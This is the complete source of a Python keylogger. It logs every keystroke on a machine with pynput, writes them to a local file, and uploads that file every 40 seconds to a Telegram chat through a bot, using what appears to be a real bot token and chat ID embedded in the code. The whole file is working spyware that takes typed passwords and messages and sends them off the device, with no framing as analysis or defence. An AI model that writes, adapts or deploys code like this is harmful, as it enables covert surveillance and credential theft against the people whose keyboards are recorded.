import telebot
from pynput import keyboard
import threading

# Telegram Bot Configuration
BOT_TOKEN = "7753605933:AAEimyri5hkMIWgypxvPWKP6bDvAsl-7nvI"  # Replace with your bot token
CHAT_ID = "1180151743"      # Replace with your chat ID
bot = telebot.TeleBot(BOT_TOKEN)

# File to store keystrokes
LOG_FILE = "keylog.txt"

# Function to capture keystrokes
def on_press(key):
    try:
        with open(LOG_FILE, "a") as log_file:
            log_file.write(f"{key.char}")
    except AttributeError:
        with open(LOG_FILE, "a") as log_file:
            log_file.write(f" {str(key)} ")

# Function to send log file to Telegram
def send_logs():
    try:
        with open(LOG_FILE, "rb") as log_file:
            bot.send_document(CHAT_ID, log_file)
        # Clear log file after sending
        open(LOG_FILE, 'w').close()
    except Exception as e:
        print(f"Error sending logs: {e}")

    # Schedule next log transfer
    threading.Timer(40, send_logs).start()  # Send logs every 40 seconds

# Start Bot Polling for Chat ID Retrieval
threading.Thread(target=lambda: bot.polling()).start()

# Keylogger Listener
with keyboard.Listener(on_press=on_press) as listener:
    print("[INFO] Keylogger is running in the background...")
    send_logs()  # Start the log transfer thread
    listener.join()
